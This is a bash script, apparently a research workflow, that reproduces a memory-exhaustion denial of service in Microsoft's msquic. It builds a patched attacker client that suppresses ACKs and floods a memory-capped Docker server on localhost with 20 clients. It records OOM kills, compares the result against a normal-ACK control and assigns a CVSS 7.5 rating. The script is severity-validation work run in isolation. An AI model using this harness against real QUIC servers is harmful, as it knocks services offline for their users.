#!/usr/bin/env bash
set -uo pipefail

REVISION="52cd4a7521c767edb4f94407e45c4f8db59e017d"
ROOT="${GITHUB_WORKSPACE:-$PWD}/.research-work/msquic-a-high"
EVIDENCE="${GITHUB_WORKSPACE:-$PWD}/.research-output/msquic-a-high"
PATCH_FILE="${GITHUB_WORKSPACE:-$PWD}/.research/severity-uplift/msquic/attacker.patch"
MEMORY_LIMIT="${MEMORY_LIMIT:-80m}"
ATTACK_CLIENTS="${ATTACK_CLIENTS:-20}"
POSITIVE_MAX_SECONDS="${POSITIVE_MAX_SECONDS:-120}"
CONTROL_SECONDS="${CONTROL_SECONDS:-60}"

rm -rf "$ROOT" "$EVIDENCE"
mkdir -p "$ROOT" "$EVIDENCE"
exec > >(tee "$EVIDENCE/workflow.log") 2>&1

cleanup() {
  pkill -f '/quicsample -client' 2>/dev/null || true
  for name in $(docker ps -a --format '{{.Names}}' | grep '^msquic-severity-' || true); do
    docker rm -f "$name" >/dev/null 2>&1 || true
  done
}
trap cleanup EXIT INT TERM

printf 'revision=%s\nmemory_limit=%s\nattack_clients=%s\npositive_max_seconds=%s\ncontrol_seconds=%s\n' \
  "$REVISION" "$MEMORY_LIMIT" "$ATTACK_CLIENTS" "$POSITIVE_MAX_SECONDS" "$CONTROL_SECONDS" \
  > "$EVIDENCE/test-parameters.txt"

cd "$ROOT"
git clone --filter=blob:none --no-checkout https://github.com/microsoft/msquic.git server
git -C server fetch --depth=1 origin "$REVISION"
git -C server checkout --detach "$REVISION"
git -C server submodule update --init --recursive --depth=1
cp -a server attacker
git -C attacker apply "$PATCH_FILE"

build_tree() {
  local tree=$1
  cmake -S "$tree" -B "$tree/build-release" -GNinja \
    -DCMAKE_BUILD_TYPE=Release \
    -DQUIC_BUILD_TEST=OFF \
    -DQUIC_BUILD_TOOLS=ON \
    -DQUIC_BUILD_SHARED=ON \
    -DQUIC_ENABLE_LOGGING=OFF \
    -DQUIC_TLS_LIB=openssl
  cmake --build "$tree/build-release" --target quicsample -j2
}

build_tree server
build_tree attacker

SERVER_BIN="$ROOT/server/build-release/bin/Release/quicsample"
ATTACKER_BIN="$ROOT/attacker/build-release/bin/Release/quicsample"
if [[ ! -x "$SERVER_BIN" || ! -x "$ATTACKER_BIN" ]]; then
  echo 'quicsample build output not found'
  find "$ROOT" -name quicsample -o -name 'libmsquic.so*' | sort
  exit 2
fi

SERVER_LD=$(find "$ROOT/server/build-release" -type f -name '*.so*' -printf '%h\n' | sort -u | paste -sd: -)
ATTACKER_LD=$(find "$ROOT/attacker/build-release" -type f -name '*.so*' -printf '%h\n' | sort -u | paste -sd: -)
LD_LIBRARY_PATH="$SERVER_LD" ldd "$SERVER_BIN" | tee "$EVIDENCE/server-ldd.txt"
LD_LIBRARY_PATH="$ATTACKER_LD" ldd "$ATTACKER_BIN" | tee "$EVIDENCE/attacker-ldd.txt"

RUNTIME="$ROOT/runtime"
mkdir -p "$RUNTIME"
cp "$SERVER_BIN" "$RUNTIME/quicsample"
find "$ROOT/server/build-release" -type f -name '*.so*' -exec cp -Lf {} "$RUNTIME/" \;
cat > "$ROOT/Dockerfile" <<'DOCKER'
FROM ubuntu:24.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update \
 && apt-get install -y --no-install-recommends ca-certificates libstdc++6 libgcc-s1 libatomic1 libnuma1 libunwind8 libssl3t64 \
 && rm -rf /var/lib/apt/lists/*
COPY runtime/ /runtime/
RUN chmod 0755 /runtime/quicsample \
 && LD_LIBRARY_PATH=/runtime ldd /runtime/quicsample \
 && ! LD_LIBRARY_PATH=/runtime ldd /runtime/quicsample | grep -q 'not found'
ENV LD_LIBRARY_PATH=/runtime
ENTRYPOINT ["/runtime/quicsample"]
DOCKER

docker build -t msquic-severity-runtime "$ROOT"

openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout "$EVIDENCE/server.key" -out "$EVIDENCE/server.crt" -days 1 \
  -subj '/CN=localhost' \
  -addext 'subjectAltName=DNS:localhost,IP:127.0.0.1' \
  >"$EVIDENCE/openssl.log" 2>&1

run_probe() {
  local output=$1
  set +e
  LD_LIBRARY_PATH="$SERVER_LD" timeout 8s "$SERVER_BIN" \
    -client -unsecure -target:localhost >"$output" 2>&1
  local rc=$?
  set -e
  return "$rc"
}

start_server() {
  local name=$1
  docker run -d -i --name "$name" \
    --network host --memory "$MEMORY_LIMIT" --memory-swap "$MEMORY_LIMIT" \
    -v "$EVIDENCE:/evidence:rw" \
    msquic-severity-runtime \
    -server -cert_file:/evidence/server.crt -key_file:/evidence/server.key
}

start_attack_clients() {
  local suppress=$1
  local seconds=$2
  local prefix=$3
  CLIENT_PIDS=""
  for i in $(seq 1 "$ATTACK_CLIENTS"); do
    if [[ "$suppress" == 1 ]]; then
      env LD_LIBRARY_PATH="$ATTACKER_LD" MSQUIC_RESEARCH_SUPPRESS_ACKS=1 \
        timeout "${seconds}s" "$ATTACKER_BIN" \
        -client -unsecure -target:localhost -keep_alive_ms:1 \
        >"$EVIDENCE/${prefix}-client-${i}.log" 2>&1 &
    else
      env LD_LIBRARY_PATH="$ATTACKER_LD" \
        timeout "${seconds}s" "$ATTACKER_BIN" \
        -client -unsecure -target:localhost -keep_alive_ms:1 \
        >"$EVIDENCE/${prefix}-client-${i}.log" 2>&1 &
    fi
    CLIENT_PIDS="$CLIENT_PIDS $!"
  done
}

stop_clients() {
  for pid in ${CLIENT_PIDS:-}; do
    kill "$pid" 2>/dev/null || true
  done
  for pid in ${CLIENT_PIDS:-}; do
    wait "$pid" 2>/dev/null || true
  done
  CLIENT_PIDS=""
}

sample_case() {
  local name=$1
  local max_seconds=$2
  local out=$3
  printf 'elapsed_s\trunning\tprobe_rc\tmemory_usage\tmemory_percent\tpids\n' > "$out"
  local start now elapsed running probe_rc stats usage percent pids
  start=$(date +%s)
  while true; do
    now=$(date +%s)
    elapsed=$((now - start))
    running=$(docker inspect -f '{{.State.Running}}' "$name" 2>/dev/null || echo false)
    if [[ "$running" == true ]]; then
      stats=$(docker stats --no-stream --format '{{.MemUsage}}|{{.MemPerc}}|{{.PIDs}}' "$name" 2>/dev/null || echo 'unknown|unknown|unknown')
      IFS='|' read -r usage percent pids <<< "$stats"
      if run_probe "$EVIDENCE/${name}-probe-${elapsed}.log"; then
        probe_rc=0
      else
        probe_rc=$?
      fi
    else
      usage='stopped'
      percent='stopped'
      pids='0'
      probe_rc=125
    fi
    printf '%s\t%s\t%s\t%s\t%s\t%s\n' "$elapsed" "$running" "$probe_rc" "$usage" "$percent" "$pids" >> "$out"
    if [[ "$running" != true || "$elapsed" -ge "$max_seconds" ]]; then
      break
    fi
    sleep 2
  done
}

set +e
positive_pass=0
for run in 1 2 3; do
  name="msquic-severity-positive-${run}"
  case_dir="$EVIDENCE/positive-${run}"
  mkdir -p "$case_dir"
  cid=$(start_server "$name")
  echo "$cid" > "$case_dir/container-id.txt"
  sleep 2
  if ! run_probe "$case_dir/baseline-probe.log"; then
    echo "positive run $run: baseline probe failed" | tee "$case_dir/verdict.txt"
    docker logs "$name" > "$case_dir/server.log" 2>&1 || true
    docker inspect "$name" > "$case_dir/inspect.json" 2>/dev/null || true
    docker rm -f "$name" >/dev/null 2>&1 || true
    continue
  fi
  start_attack_clients 1 "$POSITIVE_MAX_SECONDS" "positive-${run}"
  sample_case "$name" "$POSITIVE_MAX_SECONDS" "$case_dir/timeline.tsv"
  stop_clients
  docker logs "$name" > "$case_dir/server.log" 2>&1 || true
  docker inspect "$name" > "$case_dir/inspect.json" 2>/dev/null || true
  oom=$(docker inspect -f '{{.State.OOMKilled}}' "$name" 2>/dev/null || echo false)
  exit_code=$(docker inspect -f '{{.State.ExitCode}}' "$name" 2>/dev/null || echo unknown)
  final_running=$(docker inspect -f '{{.State.Running}}' "$name" 2>/dev/null || echo false)
  failed_probes=$(awk 'NR>1 && $3 != 0 {n++} END {print n+0}' "$case_dir/timeline.tsv")
  printf 'oom_killed=%s\nexit_code=%s\nfinal_running=%s\nfailed_probes=%s\n' \
    "$oom" "$exit_code" "$final_running" "$failed_probes" > "$case_dir/result.txt"
  if [[ "$oom" == true && "$final_running" == false && "$failed_probes" -gt 0 ]]; then
    echo 'PASS: memory exhaustion terminated the server and new client probes failed.' | tee "$case_dir/verdict.txt"
    positive_pass=$((positive_pass + 1))
  else
    echo 'NO_PASS: complete service loss was not closed in this run.' | tee "$case_dir/verdict.txt"
  fi
  docker rm -f "$name" >/dev/null 2>&1 || true
done

name='msquic-severity-control'
case_dir="$EVIDENCE/control"
mkdir -p "$case_dir"
cid=$(start_server "$name")
echo "$cid" > "$case_dir/container-id.txt"
sleep 2
control_baseline=0
if run_probe "$case_dir/baseline-probe.log"; then control_baseline=1; fi
start_attack_clients 0 "$CONTROL_SECONDS" control
sample_case "$name" "$CONTROL_SECONDS" "$case_dir/timeline.tsv"
stop_clients
control_running=$(docker inspect -f '{{.State.Running}}' "$name" 2>/dev/null || echo false)
control_oom=$(docker inspect -f '{{.State.OOMKilled}}' "$name" 2>/dev/null || echo false)
control_failed_probes=$(awk 'NR>1 && $3 != 0 {n++} END {print n+0}' "$case_dir/timeline.tsv")
docker logs "$name" > "$case_dir/server.log" 2>&1 || true
docker inspect "$name" > "$case_dir/inspect.json" 2>/dev/null || true
printf 'baseline_probe=%s\noom_killed=%s\nfinal_running=%s\nfailed_probes=%s\n' \
  "$control_baseline" "$control_oom" "$control_running" "$control_failed_probes" > "$case_dir/result.txt"
if [[ "$control_baseline" == 1 && "$control_running" == true && "$control_oom" == false && "$control_failed_probes" == 0 ]]; then
  control_pass=1
  echo 'PASS: matched normal-ACK traffic remained available within the same memory limit.' | tee "$case_dir/verdict.txt"
else
  control_pass=0
  echo 'NO_PASS: matched control did not remain fully healthy.' | tee "$case_dir/verdict.txt"
fi
docker rm -f "$name" >/dev/null 2>&1 || true

if [[ "$positive_pass" -eq 3 && "$control_pass" -eq 1 ]]; then
  overall='A_HIGH_RUNTIME_PASS'
elif [[ "$positive_pass" -gt 0 && "$control_pass" -eq 1 ]]; then
  overall='A_HIGH_RUNTIME_PARTIAL'
else
  overall='A_HIGH_NOT_CLOSED'
fi

cat > "$EVIDENCE/VERDICT.txt" <<EOF
verdict=$overall
positive_oom_service_loss_runs=$positive_pass/3
matched_control_pass=$control_pass
cvss_candidate_if_pass=CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5 High
claim_boundary=Only a completed OOM/service-loss run with a healthy matched normal-ACK control supports A:H.
EOF

sha256sum $(find "$EVIDENCE" -type f -print | sort) > "$EVIDENCE/SHA256SUMS" 2>/dev/null || true
cat "$EVIDENCE/VERDICT.txt"
set -e
